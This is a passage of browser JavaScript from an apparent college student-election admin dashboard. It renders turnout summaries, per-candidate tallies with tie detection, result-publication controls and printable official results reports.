        details = await Promise.all(live.map(e => fetch(`${ELECTIONS_API}?id=${e.id}`).then(r => r.json())));
    } catch (e) {
        if (renderToken === resultsRenderToken) el.innerHTML = resultsTabBar() + '<div class="alert alert-error">Could not load election results.</div>';
        return;
    }
    if (renderToken !== resultsRenderToken) return;
    // Cache for the CSV export button on the Detail tab.
    details.forEach(d => { electionDetailsCache[d.id] = d; });
    // Snapshot for theme-driven chart re-renders (updateResultsChartsTheme).
    overviewDetailsCache = details;

    const totalPositions = details.reduce((a,d) => a + (d.positions || []).length, 0);
    const totalBallots   = details.reduce((a,d) => a + (d.ballots_cast || 0), 0);

    // A "combined turnout" across elections is NOT meaningful: a DSG ballot
    // is scoped to one faculty, so summing each election's eligible count
    // double-counts students who are eligible for several DSG elections, and
    // the numerator counts one student once per election they voted in. The
    // result was a percentage that could exceed 100% and meant nothing.
    // Turnout is therefore reported PER ELECTION (in the table below), and
    // the headline figure is participation — how many distinct people have
    // voted at least once — which is well defined.

    // Distinct people who have voted in at least one active election. Computed
    // from each election's own ballots, de-duplicated client-side is not
    // possible (the API returns a count, not the ids), so the server-side
    // distinct figure is requested per election and we take the MAX as a
    // lower bound: any voter of N elections is counted N times, so the
    // honest headline is the largest single-election turnout.
    const anyVoted = details.filter(d => (d.ballots_cast || 0) > 0).length;
    const bestTurnout = details.reduce((best, d) =>
        resultTurnoutPercent(d) > resultTurnoutPercent(best) ? d : best, details[0]);

    const openNow = details.filter(d => d.status === 'ongoing').length;
    const closedCount = details.filter(d => electionStatusGroup(d.status) === 'closed').length;
    const totalDecided = details.reduce((sum, detail) => sum + (detail.positions || []).filter(position => (position.candidates || []).some(candidate => (candidate.vote_count || 0) > 0)).length, 0);
    const bestTurnoutPct = resultTurnoutPercent(bestTurnout);

    const strip = `
    <section class="ops-ledger results-ledger" aria-label="Results summary">
        ${metricCard({label:'Contests tracked', value:details.length, detail:`${openNow} currently accepting ballots · ${closedCount} ended`, percent:details.length ? Math.round((openNow / details.length) * 100) : null, ratioLabel:'Accepting ballots'})}
        ${metricCard({label:'Ballot positions', value:totalPositions, detail:`${totalDecided} of ${totalPositions} positions have votes`, percent:totalPositions ? Math.round((totalDecided / totalPositions) * 1000) / 10 : null, ratioLabel:'With votes'})}
        ${metricCard({label:'Ballots recorded', value:totalBallots, detail:anyVoted ? `Participation in ${anyVoted} of ${details.length} contests` : 'No ballots submitted yet', percent:details.length ? Math.round((anyVoted / details.length) * 100) : null, ratioLabel:'Contests with ballots'})}
        ${metricCard({label:'Highest turnout', value:`${bestTurnoutPct}%`, detail:bestTurnout ? shortName(bestTurnout.name, 32) : 'No participation yet', percent:bestTurnoutPct, ratioLabel:'Highest turnout'})}
    </section>`;

    const turnoutData = resultsTurnoutSeries(details);
    const ballotsData = resultsBallotSeries(details);
    const orgBallotTotal = ballotsData.reduce((sum, item) => sum + item.ballots, 0);
    const resultsYear = (resultsSchoolYearList().find(year => String(year.id) === String(resultsSchoolYearId)) || {}).label;

    const charts = `
    <div class="chart-grid results-chart-grid" aria-label="Results comparisons">
        <section class="chart-card">
            <div class="chart-card-head"><h3 class="chart-card-title">Recent election turnout</h3><span>Up to 8 contests</span></div>
            <p class="chart-card-sub">Share of eligible students who submitted a ballot in each election's own scope${resultsYear ? ` · SY ${escapeHtml(resultsYear)}` : ''}.</p>
            <div class="chart-box tall"><canvas id="resultsTurnoutChart" role="img" aria-describedby="resultsTurnoutData" aria-label="Turnout for the eight most recent started elections. The exact percentage appears beside each bar."></canvas></div>
            <p class="chart-card-data sr-only" id="resultsTurnoutData">${turnoutData.map(item => `${escapeHtml(item.fullName)}: ${item.turnout}% turnout`).join(' &middot; ') || 'No turnout recorded yet.'}</p>
        </section>
        <section class="chart-card">
            <div class="chart-card-head"><h3 class="chart-card-title">Ballots by organization</h3><span>Started elections</span></div>
            <p class="chart-card-sub">These are ballot records, not unique students; one student may vote in SSG and faculty contests.</p>
            <div class="chart-box tall"><canvas id="resultsBallotsChart" role="img" aria-describedby="resultsBallotsData" aria-label="Donut chart of ballots recorded for each school-wide or faculty organization. The center shows the total ballots and the legend lists each organization's count."></canvas></div>
            <p class="chart-card-data sr-only" id="resultsBallotsData">${ballotsData.map(item => `${escapeHtml(item.label)}: ${item.ballots.toLocaleString()} ballots of ${orgBallotTotal.toLocaleString()} total`).join(' &middot; ') || 'No ballots recorded yet.'}</p>
        </section>
    </div>`;

    // ---- Per-election summary table: the actual "outside" view ----------
    const rows = details.map(d => {
        const pct = resultTurnoutPercent(d);
        const positions = d.positions || [];
        const decided = positions.filter(p => (p.candidates || []).some(c => (c.vote_count || 0) > 0)).length;
        const ties = positions.filter(p => computeWinners(p).tie).length;
        const meterCls = pct === 0 ? 'none' : pct < 30 ? 'low' : '';
        return `
        <tr>
            <td>
                <span class="ov-name">${escapeHtml(d.name)}</span>
                <span class="ov-sub">${d.type === 'DSG' ? escapeHtml(d.department || 'No faculty set') : 'School-wide (SSG)'}${d.target_school_year_label ? ' · SY ' + escapeHtml(d.target_school_year_label) : ''}</span>
            </td>
            <td><span class="status-large ${statusClass(d.status)}"><span class="status-dot"></span>${statusLabel(d.status)}</span></td>
            <td class="num">${d.ballots_cast || 0} / ${d.eligible_voters || 0}</td>
            <td>
                <div class="meter">
                    <div class="meter-track"><div class="meter-fill ${meterCls}" style="width:${Math.max(0, Math.min(100, pct))}%"></div></div>
                    <span class="meter-label">${pct}%</span>
                </div>
            </td>
            <td class="num">${decided} / ${positions.length}${ties ? ` <span class="status-pill suspended">${ties} tied</span>` : ''}</td>
            <td class="num"><button class="btn btn-secondary btn-sm" onclick="resultsView='detail'; renderResults(${d.id});">Open</button></td>
        </tr>`;
    }).join('');

    const table = `
    <section class="ops-panel results-panel">
        <div class="ops-panel-heading"><div><span class="eyebrow">Participation register</span><h3>Contest-by-contest turnout</h3></div><span>${details.length} records</span></div>
        <p class="ops-panel-intro">Ballots count people who voted against students eligible within each election's own scope.</p>
        <div class="table-scroll">
        <table class="ov-table">
            <thead><tr><th scope="col">Election</th><th scope="col">Status</th><th scope="col" class="num">Ballots</th><th scope="col">Turnout</th><th scope="col" class="num">Positions decided</th><th scope="col"><span class="sr-only">Actions</span></th></tr></thead>
            <tbody>${rows}</tbody>
        </table>
        </div>
    </section>`;

    // ---- What needs a human decision ------------------------------------
    const flags = [];
    details.forEach(d => {
        (d.positions || []).forEach(p => {
            const w = computeWinners(p);
            if (w.tie) {
                flags.push({
                    tone: 'warn',
                    text: `<strong>${escapeHtml(d.name)}</strong> — "${escapeHtml(p.title)}" is tied at ${w.cutoffVotes} vote${w.cutoffVotes===1?'':'s'}. There is no winner until you break the tie.`,
                });
            }
        });
        const anyVotes = (d.positions || []).some(p => (p.candidates || []).some(c => (c.vote_count || 0) > 0));
        if (!anyVotes) {
            flags.push({
                tone: 'info',
                text: `<strong>${escapeHtml(d.name)}</strong> has no ballots yet${d.status === 'scheduled' ? ' — it has not opened for voting' : ''}.`,
            });
        }
    });

    const flagsHtml = flags.length ? `
    <section class="ops-panel attention-panel">
        <div class="ops-panel-heading"><div><span class="eyebrow">Human review</span><h3>Needs your attention</h3></div><span>${flags.length} flags</span></div>
        <p class="ops-panel-intro">Issues the numbers cannot resolve on their own.</p>
        <div class="ov-flags">
            ${flags.slice(0, 8).map(f => `<div class="ov-flag ${f.tone}"><span class="flag-code">${f.tone === 'warn' ? 'Review' : 'Notice'}</span><span>${f.text}</span></div>`).join('')}
        </div>
        ${flags.length > 8 ? `<p class="chart-legend-note">+ ${flags.length - 8} more flags</p>` : ''}
    </section>` : '';

    el.innerHTML = resultsTabBar() + `
    <div class="register-heading compact">
        <div><h2>Results overview</h2><p>Participation and contest status for the selected school year. Candidate-level tallies and publication controls are in election detail.</p></div>
    </div>
    ${yearTools}
    ${strip}
    ${charts}
    <div class="results-workspace">
        ${table}
        ${flagsHtml}
    </div>`;

    renderResultsCharts(details);
}

// Truncates a long election name for a tile, without cutting mid-word when
// possible.
function shortName(name, max){
    const s = String(name || '');
    if (s.length <= max) return s;
    const cut = s.slice(0, max);
    const sp = cut.lastIndexOf(' ');
    return (sp > max * 0.6 ? cut.slice(0, sp) : cut) + '…';
}

function adminResultRowsHtml(position, status){
    const candidates = position.candidates || [];
    if (!candidates.length) return '<p class="muted">No candidates on this position.</p>';
    const total = candidates.reduce((sum, candidate) => sum + (candidate.vote_count || 0), 0);
    const outcome = computeWinners(position);
    const winners = new Set(outcome.winners);
    const tiedCandidates = new Set(outcome.tiedCandidates);
    const resultsFinal = ['closed', 'archived', 'ended'].includes(status);
    return candidates.map(candidate => {
        const votes = candidate.vote_count || 0;
        const pct = total > 0 ? Math.round((votes / total) * 100) : 0;
        const isWinner = total > 0 && winners.has(candidate);
        const isCutoffTie = total > 0 && tiedCandidates.has(candidate);
        const stateClass = isWinner ? ' is-winner' : (isCutoffTie ? ' is-cutoff-tie' : '');
        const badge = isWinner
            ? `<span class="leader-badge">${resultsFinal ? 'Winner' : 'Leading'}</span>`
            : (isCutoffTie ? '<span class="leader-badge">Cutoff tie</span>' : '');
        const candidateMeta = [candidate.department, candidate.candidate_year].filter(Boolean).join(' · ');
        return `
        <div class="result-row${stateClass}">
            <div class="result-header">
                <span>${badge}${escapeHtml(candidate.name)} ${candidate.party && candidate.party !== 'No Party / Independent' ? `<span class="candidate-party">${escapeHtml(candidate.party)}</span>` : ''}</span>
                <strong>${votes} <small>vote${votes === 1 ? '' : 's'} · ${pct}%</small></strong>
            </div>
            ${candidateMeta ? `<div class="candidate-meta">${escapeHtml(candidateMeta)}</div>` : ''}
            <div class="progress-bar-track"><div class="progress-bar-fill" style="width:${pct}%;"></div></div>
        </div>`;
    }).join('');
}

// ------------------------------------------------------------------
// ELECTION DETAIL — the tallies, plus the controls that change something
// ------------------------------------------------------------------
async function renderDetailView(focusId, renderToken = resultsRenderToken){
    const el = document.getElementById('panel-results');

    el.innerHTML = `
        <div class="skeleton skel-line w40" style="height:16px;"></div>
        ${'<div class="skeleton skel-card"></div>'.repeat(2)}
    `;
    try {
        const res = await fetch(ELECTIONS_API);
        const allElections = await res.json();
        if (renderToken !== resultsRenderToken) return;

        if (focusId) {
            const focusedElection = allElections.find(e => String(e.id) === String(focusId));
            if (focusedElection && focusedElection.target_school_year_id != null) {
                resultsSchoolYearId = String(focusedElection.target_school_year_id);
            }
        }
        ensureResultsSchoolYearId();
        const scopedElections = filterResultsElections(allElections, resultsSchoolYearId);
        // A focused deep-link still narrows to its own record; otherwise the
        // optional election filter narrows the school-year list to one contest.
        const elections = focusId
            ? scopedElections.filter(e => String(e.id) === String(focusId))
            : scopedElections.filter(e => e.status !== 'draft' && (!resultsElectionId || String(e.id) === String(resultsElectionId)));

        let html = (!focusId ? resultsTabBar() : '');
        if (focusId) {
            html += `<div class="results-back-row"><button class="btn btn-secondary btn-sm" onclick="resultsView='detail'; renderResults()">&larr; Results desk</button></div>`;
        }
        html += resultsSchoolYearPicker(allElections);
        if (!focusId && scopedElections.length) {
            html += `<div class="register-tools results-year-tools"><div class="register-tools-summary"><span class="eyebrow">Filter the results</span><span>${elections.length} of ${scopedElections.length} contests in view</span></div><label class="field-inline" for="resultsElectionFilter"><span>Election</span><select id="resultsElectionFilter" onchange="changeResultsElection(this.value)"><option value="">All elections</option>${scopedElections.filter(e => e.status !== 'draft').map(e => { const id = escapeHtml(String(e.id)); return `<option value="${id}" ${String(resultsElectionId) === String(e.id) ? 'selected' : ''}>${escapeHtml(e.name)}</option>`; }).join('')}</select></label></div>`;
        }
        html += `
            <div class="register-heading compact">
                <div><span class="eyebrow">${focusId ? 'Selected contest' : 'Candidate tallies'}</span><h2>${focusId ? 'Official result record' : 'Election detail'}</h2><p>Administrators can always inspect live results. Student publication is controlled separately for each election.</p></div>
            </div>`;

        if (!elections.length) {
            html += `<div class="empty-state"><span class="empty-code">00</span><h3>${focusId ? 'Election not found in this school year' : 'No election records in this school year'}</h3><p>${focusId ? 'Return to the register and choose another record.' : 'Choose another school year or create an election targeted at this one.'}</p></div>`;
        } else {
            const details = await Promise.all(elections.map(e => fetch(`${ELECTIONS_API}?id=${e.id}`).then(r => r.json())));
            if (renderToken !== resultsRenderToken) return;

            details.forEach(detail => {
                // Populate the cache in the same pass that builds the markup,
                // so the CSV button below can never render before its data
                // exists. (It previously depended on this loop having run.)
                electionDetailsCache[detail.id] = detail;
                const visibleToStudents = detail.public_results_visible === true;

                // Per-election figures. Each one states what it counts, and the
                // turnout tile says WHICH population the denominator is — a
                // DSG election is only open to its own faculty, so "0 of 2
                // eligible" is only meaningful next to that fact.
                const scope = detail.type === 'DSG'
                    ? `${detail.department || 'this faculty'} students`
                    : 'all active students school-wide';
                const posList = detail.positions || [];
                const decidedCount = posList.filter(p => (p.candidates||[]).some(c => (c.vote_count||0) > 0)).length;
                const tieCount = posList.filter(p => computeWinners(p).tie).length;
                const turnoutPct = resultTurnoutPercent(detail);
                const averageVotes = posList.length ? (detail.vote_count || 0) / posList.length : 0;
                const voteDensity = Number.isInteger(averageVotes) ? String(averageVotes) : averageVotes.toFixed(1);

                const figures = `
                <section class="ops-ledger detail-ledger" aria-label="Election figures">
                    ${metricCard({label:'Turnout', value:`${turnoutPct}%`, detail:`${detail.ballots_cast || 0} ballots cast · ${detail.eligible_voters || 0} eligible · ${scope}`, percent:turnoutPct, ratioLabel:'Ballots cast'})}
                    ${metricCard({label:'Positions', value:posList.length, detail:`${decidedCount} with votes${tieCount ? ` · ${tieCount} tied` : ' · no ties'}`, percent:posList.length ? Math.round((decidedCount / posList.length) * 1000) / 10 : null, ratioLabel:'With votes'})}
                    ${metricCard({label:'Candidate votes', value:detail.vote_count || 0, detail:`Across all ballot positions · ${voteDensity} votes per position`})}
                </section>`;

                html += `
                <article class="ops-panel election-result-record">
                    <header class="result-record-heading">
                        <div>
                            <h3>${escapeHtml(detail.name)}</h3>
                            <div class="record-badges"><span class="status-large ${statusClass(detail.status)}"><span class="status-dot"></span>${statusLabel(detail.status)}</span>${syBadgeHtml(detail.target_school_year_label)}</div>
                        </div>
                        <button class="btn btn-secondary btn-sm" onclick="exportResultsCSV(electionDetailsCache[${detail.id}])">Export CSV</button>
                    </header>
                    ${figures}
                    <div class="publication-row">
                        <div><strong>Student publication</strong><span>${visibleToStudents ? 'Results are currently visible to students.' : 'Results are currently hidden from students.'} Public results are limited to the current school year and one calendar month after the election ends.</span></div>
                        ${visibilityButtons(detail.id, detail.results_visibility)}
                    </div>
                    <div class="result-divider"></div>`;

                const positions = detail.outcome?.positions || detail.positions || [];
                if (!positions.length) {
                    html += '<p class="muted">No positions set up yet.</p>';
                }

                // This is the "inside" view — the per-candidate bar chart
                // that used to sit on the Overview. Rendered into a
                // dedicated container per election and drawn after the HTML
                // lands, so Chart.js sizes against a canvas that is already
                // in the document.
                positions.forEach((pos, posIdx) => {
                    const cands = pos.candidates || [];
                    const total = cands.reduce((a,c) => a + (c.vote_count || 0), 0);
                    const yearNote = pos.year_restriction ? `<span class="year-note">Visible only to ${escapeHtml(pos.year_restriction)}</span>` : '';
                    const tie = computeWinners(pos).tie;
                    const uncontested = cands.length === 1;
                    const seats = pos.winner_count || 1;

                    html += `<section class="position-result">
                        <header class="position-result-heading">
                            <div><h4>${escapeHtml(pos.title)}</h4>${yearNote}</div>
                            <span>${total} vote${total===1?'':'s'} cast · ${seats > 1 ? `${seats} seats to fill` : '1 seat to fill'}${tie ? ' · <span class="status-pill suspended">Tie</span>' : ''}${uncontested ? ' · <span class="status-pill normal">Uncontested</span>' : ''}</span>
                        </header>`;

                    if (!cands.length) {
                        html += '<p class="muted">No candidates on this position.</p>';
                    } else {
                        // No per-position chart here. The rows above already
                        // carry every candidate's count, share and progress
                        // bar, so a chart directly beneath them restates the
                        // same numbers for ~150px of vertical space. Charts
                        // are reserved for the Overview, where they compare
                        // things a list of rows cannot.
                        html += adminResultRowsHtml(pos, detail.status);
                        if (uncontested) {
                            html += '<p class="chart-legend-note">Uncontested — only one candidate stood.</p>';
                        }
                    }
                    html += '</section>';
                });

                html += '</article>';
            });
        }

        if (renderToken === resultsRenderToken) el.innerHTML = html;
    } catch (e) {
        if (renderToken === resultsRenderToken) el.innerHTML = '<div class="alert alert-error">Could not load results.</div>';
    }
}

// ------------------------------------------------------------------
// REPORTS — print-only official documents
// ------------------------------------------------------------------
let reportType = 'General'; // 'General' | 'SSG' | 'DSG'
let lastReportData = null;

function reportMatchesType(election){
    return reportType === 'General' || election.type === reportType;
}

function reportOrdinal(rank){
    if (rank % 100 >= 11 && rank % 100 <= 13) return `${rank}th`;
    return `${rank}${({1:'st',2:'nd',3:'rd'})[rank % 10] || 'th'}`;
}

function reportCandidateClass(candidate){
    return `rank-${candidate.rank}${candidate.is_winner ? ' is-winner' : ''}`;
}

function computeWinners(position){
    const winnerCount = Math.max(1, position.winner_count || 1);
    const candidates = (position.candidates || []).slice().sort((a,b) => (b.vote_count||0) - (a.vote_count||0));
    const noVotes = candidates.length > 0 && candidates.every(c => !(c.vote_count||0));
    const tie = !!position.has_tie;
    // The cutoff is the rank of the candidate occupying the last seat; a
    // cutoff tie leaves every candidate at that rank unfilled.
    const boundaryRank = candidates.length >= winnerCount ? Number(candidates[winnerCount - 1].rank || 0) : Infinity;
    return {
        winners: noVotes ? [] : (tie ? candidates.filter(c => (c.rank || 0) < boundaryRank) : candidates.slice(0, winnerCount)),
        tiedCandidates: tie && !noVotes ? candidates.filter(c => (c.rank || 0) === boundaryRank) : [],
        tie,
        noVotes,
        cutoffVotes: position.cutoff_votes || 0,
    };
}

function buildReportSections(details){
    return details.map(detail => {
        const faculty = (settingsData.departments || []).find(d => d.code === detail.department);
        const electionLabel = detail.type === 'DSG'
            ? `DSG · ${faculty?.name || detail.department || 'Faculty'}`
            : 'SSG';
        const positions = (detail.outcome?.positions || detail.positions || []).map(position => {
            const candidates = (position.candidates || []).map((candidate, index) => ({
                ...candidate,
                rank: candidate.rank || index + 1,
                vote_count: Number(candidate.vote_count || 0),
            }));
            const result = computeWinners({...position, candidates});
            const rankedCandidates = candidates.map(candidate => ({
                ...candidate,
                is_winner: result.winners.includes(candidate),
            }));
            return {title: position.title, candidates: rankedCandidates, winnerCount: position.winner_count || 1, ...result};
        });
        return {
            heading: `${electionLabel} — ${detail.name}`,
            electionLabel,
            electionName: detail.name,
            type: detail.type,
            positions,
        };
    });
}

// The official documents use a spaced en-dash school year ("2026 – 2027")
// rather than the raw label from settings ("2026-2027").
function reportYearLabel(label){
    const value = String(label || '').trim();
    const match = value.match(/^(\d{4})\s*[-–]\s*(\d{4})$/);
    return match ? `${match[1]} \u2013 ${match[2]}` : value;
}

function reportOrganizationName(section){
    if (section.type === 'SSG') return 'SUPREME STUDENT GOVERNMENT (SSG)';
    return String(section.electionLabel || '').replace(/^DSG\s*·\s*/, '').toUpperCase();
}

// Shared by the on-screen preview and the printable document so both show
// the same official header on every election page.
function reportPaperHeader(section, type, schoolYearLabel){
    const title = type === 'General' ? 'GENERAL RESULTS' : 'WINNERS RESULTS';
    // Seal (1.08in square) and script wordmark (2.17 x 0.36in), centered above
    // the title block exactly as in the official .docx templates. Paths are
    // relative to admin/; the print window gets a <base> so they resolve there too.
    return `
        <img class="report-paper-seal" src="../assets/images/acc-seal.png" alt="Aklan Catholic College seal" width="104" height="104">
        <img class="report-paper-wordmark" src="../assets/images/acc-wordmark.jpeg" alt="Aklan Catholic College" width="208" height="35">
        <p class="report-paper-kicker">Official Elections</p>
        <p class="report-paper-year">${escapeHtml(reportYearLabel(schoolYearLabel))}</p>
        <h3 class="report-paper-title">${title}</h3>
        <p class="report-paper-org">${escapeHtml(reportOrganizationName(section))}</p>
        <p class="report-paper-election">${escapeHtml(String(section.electionName || '').toUpperCase())}</p>`;
}

async function renderReportsView(renderToken = resultsRenderToken){
    destroyResultsCharts();
    const el = document.getElementById('panel-results');
    el.innerHTML = resultsTabBar() + '<div class="skeleton skel-card" style="height:220px;"></div>';
    await loadSettingsData();
    if (renderToken !== resultsRenderToken) return;
    ensureResultsSchoolYearId();

    let allElections = [];
    try {
        const response = await fetch(ELECTIONS_API);
        allElections = await response.json();
    } catch (error) {
        if (renderToken === resultsRenderToken) el.innerHTML = resultsTabBar() + '<div class="alert alert-error">Could not load elections.</div>';
        return;
    }
    if (renderToken !== resultsRenderToken) return;
    const scopedElections = filterResultsElections(allElections, resultsSchoolYearId);
    const matching = scopedElections.filter(reportMatchesType);
    const typePills = `
        <div class="report-scope-toggle" role="group" aria-label="Report scope">
            <button type="button" class="${reportType==='General'?'selected':''}" aria-pressed="${reportType==='General'}" onclick="reportType='General'; renderReportsView();">General</button>
            <button type="button" class="${reportType==='SSG'?'selected':''}" aria-pressed="${reportType==='SSG'}" onclick="reportType='SSG'; renderReportsView();">School-wide SSG</button>
            <button type="button" class="${reportType==='DSG'?'selected':''}" aria-pressed="${reportType==='DSG'}" onclick="reportType='DSG'; renderReportsView();">Faculty DSG</button>
        </div>`;
    const listHtml = matching.length
        ? `<ul class="report-source-list">${matching.map(e => `<li><div><strong>${escapeHtml(e.name)}</strong><span>${e.type==='DSG' ? escapeHtml(e.department||'Faculty not set') : 'Supreme Student Government'}</span></div><span class="status-large ${statusClass(e.status)}"><span class="status-dot"></span>${statusLabel(e.status)}</span></li>`).join('')}</ul>`
        : `<p class="settings-empty">No ${reportType === 'General' ? 'SSG or DSG' : reportType} elections are targeted at this school year yet.</p>`;
    const description = reportType === 'General'
        ? 'Include every SSG and DSG candidate with ranking and vote count. Each election starts on a separate printed page.'
        : 'Prepare a winners-only record for the school year these officers will serve.';
    el.innerHTML = `
        ${resultsTabBar()}
        <div class="register-heading compact">
            <div><span class="eyebrow">Official documents</span><h2>Results reports</h2><p>${description}</p></div>
            <div class="activity-heading"><span class="live-dot"></span>${matching.length} source ${matching.length === 1 ? 'election' : 'elections'}</div>
        </div>
        ${resultsSchoolYearPicker(allElections)}
        <p class="settings-note results-live-status" id="resultsStatus" role="status" aria-live="polite">Ready to generate an official report for ${escapeHtml((resultsSchoolYearList().find(sy => String(sy.id) === String(resultsSchoolYearId)) || {}).label || 'this school year')}.</p>
        <div class="report-workspace">
            <aside class="report-controls">
                <div class="settings-section-heading"><div><h3>Report scope</h3><p>Choose the report type. The school year follows the Results filter.</p></div></div>
                ${typePills}
                <h4>Included elections</h4>
                ${listHtml}
                <button class="btn btn-primary btn-large" ${!matching.length?'disabled':''} onclick="generateReport()">Generate official report</button>
                <p class="settings-note">Unfinished elections and tied positions are clearly marked in the document.</p>
            </aside>
            <div id="reportPreviewArea" class="report-preview" aria-busy="false"></div>
        </div>`;
}

function reportSectionsForPrint(){
    if (!lastReportData) return [];
    return lastReportData.sections.filter((_, index) => lastReportData.selected[index]);
}

function toggleAllReportSections(on){
    if (!lastReportData) return;
    lastReportData.selected = lastReportData.sections.map(() => on);
    renderReportPreview();
}

function toggleReportSection(index, on){
    if (!lastReportData) return;
    lastReportData.selected[index] = on;
    renderReportPreview();
}

// Announces report progress in the persistent status region (role="status").
function setResultsStatus(message){
    const status = document.getElementById('resultsStatus');
    if (status) status.textContent = message;
}

async function generateReport(){
    const previewArea = document.getElementById('reportPreviewArea');
    previewArea.setAttribute('aria-busy', 'true');
    setResultsStatus('Building the official document…');
    previewArea.innerHTML = '<div class="skeleton skel-card" style="height:160px;"></div>';
    const requestToken = ++reportGenerateToken;
    const schoolYearId = ensureResultsSchoolYearId();
    const schoolYear = resultsSchoolYearList().find(sy => String(sy.id) === String(schoolYearId));
    const response = await fetch(ELECTIONS_API);
    const allElections = await response.json();
    if (requestToken !== reportGenerateToken || String(resultsSchoolYearId) !== String(schoolYearId)) return;
    const matching = filterResultsElections(allElections, resultsSchoolYearId).filter(reportMatchesType);
    if (!matching.length) {
        previewArea.setAttribute('aria-busy', 'false');
        previewArea.innerHTML = '<div class="alert alert-warning">Nothing to report — no matching elections.</div>';
        setResultsStatus('No matching elections for this scope.');
        return;
    }
    try {
        const details = await Promise.all(matching.map(e => fetch(`${ELECTIONS_API}?id=${e.id}`).then(r => r.json())));
        if (requestToken !== reportGenerateToken || String(resultsSchoolYearId) !== String(schoolYearId)) return;
        const sections = buildReportSections(details);
        lastReportData = {
            type: reportType,
            schoolYearLabel: schoolYear ? schoolYear.label : '',
            sections,
            selected: sections.map(() => true),
            anyUnfinished: matching.some(e => !['closed', 'archived', 'ended'].includes(e.status)),
        };
        renderReportPreview();
        previewArea.setAttribute('aria-busy', 'false');
        setResultsStatus(`Report ready — ${sections.length} ${sections.length === 1 ? 'election' : 'elections'} included.`);
    } catch (error) {
        if (requestToken === reportGenerateToken) {
            previewArea.setAttribute('aria-busy', 'false');
            previewArea.innerHTML = '<div class="alert alert-error">Could not generate the report.</div>';
            setResultsStatus('Could not generate the report.');
        }
    }
}

function renderReportPreview(){
    const previewArea = document.getElementById('reportPreviewArea');
    if (!lastReportData) return;
    const {type, schoolYearLabel, anyUnfinished} = lastReportData;
    const sections = reportSectionsForPrint();
    const anyTies = sections.some(section => section.positions.some(position => position.tie));
    const totalWinners = sections.reduce((total, section) => total + section.positions.reduce((sum, position) => sum + position.winners.length, 0), 0);
    const totalCandidates = sections.reduce((total, section) => total + section.positions.reduce((sum, position) => sum + position.candidates.length, 0), 0);
    const allSelected = lastReportData.selected.length > 0 && lastReportData.selected.every(Boolean);
    const sectionPicker = `
        <section class="report-section-picker">
            <div class="report-picker-heading"><h4>Choose report sections</h4><label><input type="checkbox" id="reportSelectAll" ${allSelected ? 'checked' : ''} onchange="toggleAllReportSections(this.checked)"> Select all</label></div>
            <div id="reportSectionList">
                ${lastReportData.sections.map((section, index) => `<div class="report-section-row"><input type="checkbox" id="reportSection${index}" ${lastReportData.selected[index] ? 'checked' : ''} onchange="toggleReportSection(${index}, this.checked)"><label for="reportSection${index}">${escapeHtml(section.heading)}</label></div>`).join('')}
            </div>
            <p class="settings-note">The printed report includes every checked election.</p>
        </section>`;
    const sectionsHtml = sections.map(section => {
        const general = type === 'General';
        const body = general ? section.positions.map(position => `
                <div class="report-position">
                    <h5>${escapeHtml(position.title)}</h5>
                    <table class="general-position-table"><tbody>
                        ${position.candidates.length ? position.candidates.map(candidate => `
                            <tr class="${reportCandidateClass(candidate)}"><td class="candidate-rank">${reportOrdinal(candidate.rank)}</td><td class="candidate-name">${escapeHtml(candidate.name)}</td><td class="candidate-votes">${candidate.vote_count.toLocaleString('en-US')}</td></tr>`).join('') : `<tr><td colspan="3" class="muted">No candidates on this position</td></tr>`}
                    </tbody></table>
                    ${position.tie ? '<p class="tie-note">Tie at the cutoff — the tied seat remains unfilled.</p>' : ''}
                </div>`).join('') : `<table class="report-winners-table"><thead><tr><th scope="col">Position</th><th scope="col">Candidate Name</th></tr></thead><tbody>${section.positions.map(position => {
                const winnerRows = position.winners.map(winner => `<tr><td>${escapeHtml(position.title)}</td><td>${escapeHtml(winner.name)}</td></tr>`).join('');
                const tieRow = position.tie ? `<tr><td>${escapeHtml(position.title)}</td><td class="tie-cell"><strong>Tie — seat unfilled</strong>${position.tiedCandidates.length ? `<br>Cutoff: ${position.tiedCandidates.map(candidate => escapeHtml(candidate.name)).join(', ')}` : ''}</td></tr>` : '';
                return winnerRows || tieRow || `<tr><td>${escapeHtml(position.title)}</td><td class="who-none">${position.noVotes ? 'No votes cast for this position' : 'No candidates on this position'}</td></tr>`;
            }).join('')}</tbody></table>`;
        return `
        <section class="report-section report-paper ${general ? 'general-section' : 'winners-section'}">
            ${reportPaperHeader(section, type, schoolYearLabel)}
            ${body}
        </section>`;
    }).join('');
    previewArea.innerHTML = `
        <article class="ops-panel report-document">
            <header class="report-document-heading">
                <div><span class="eyebrow report-preview-label">Official results · ${escapeHtml(schoolYearLabel)}</span><h3>${type === 'General' ? 'General candidate rankings' : `${type} elected officers`}</h3><span>${type === 'General' ? `${totalCandidates} candidates` : `${totalWinners} winners`} · ${sections.length} included ${sections.length === 1 ? 'election' : 'elections'}</span></div>
                <div class="report-actions">
                    <button class="btn btn-secondary btn-sm" onclick="openReportPrintPreview(false)"><svg viewBox="0 0 24 24" width="16" height="16" fill="none" stroke="currentColor" stroke-width="1.8" aria-hidden="true"><path d="M6 9V3h12v6M6 18H4a2 2 0 0 1-2-2v-5a2 2 0 0 1 2-2h16a2 2 0 0 1 2 2v5a2 2 0 0 1-2 2h-2"/><path d="M6 14h12v7H6z"/></svg>Print preview</button>
                </div>
            </header>
            <p class="settings-note">Print preview opens a clean document. Use your browser's print dialog to print it.</p>
            ${sectionPicker}
            ${anyTies ? '<div class="alert alert-warning">One or more positions are tied — the affected seats remain unfilled.</div>' : ''}
            ${anyUnfinished ? '<div class="alert alert-info">One or more included elections have not ended yet — this document reflects current vote counts, not final results.</div>' : ''}
            ${sections.length ? sectionsHtml : '<p class="muted">No elections selected — check at least one section above.</p>'}
        </article>`;
}

function reportPrintableHTML(){
    if (!lastReportData) return null;
    const {type, schoolYearLabel} = lastReportData;
    const sections = reportSectionsForPrint();
    if (!sections.length) return null;
    const sectionsHtml = sections.map(section => {
        const general = type === 'General';
        const generalPositions = section.positions.map(position => {
            const rows = position.candidates.length
                ? `<table class="general-position-table" aria-label="${escapeHtml(position.title)} candidate rankings"><tbody>${position.candidates.map(candidate => `<tr class="${reportCandidateClass(candidate)}"><td class="candidate-rank">${reportOrdinal(candidate.rank)}</td><td class="candidate-name">${escapeHtml(candidate.name)}</td><td class="candidate-votes">${candidate.vote_count.toLocaleString('en-US')}</td></tr>`).join('')}</tbody></table>`
                : '<p class="muted">No candidates on this position</p>';
            return `<div class="general-position"><h4>${escapeHtml(position.title)}</h4>${rows}${position.tie ? '<p class="tie-note">Tie at the cutoff — the tied seat remains unfilled.</p>' : ''}</div>`;
        }).join('');
        const winnerRows = section.positions.map(position => {
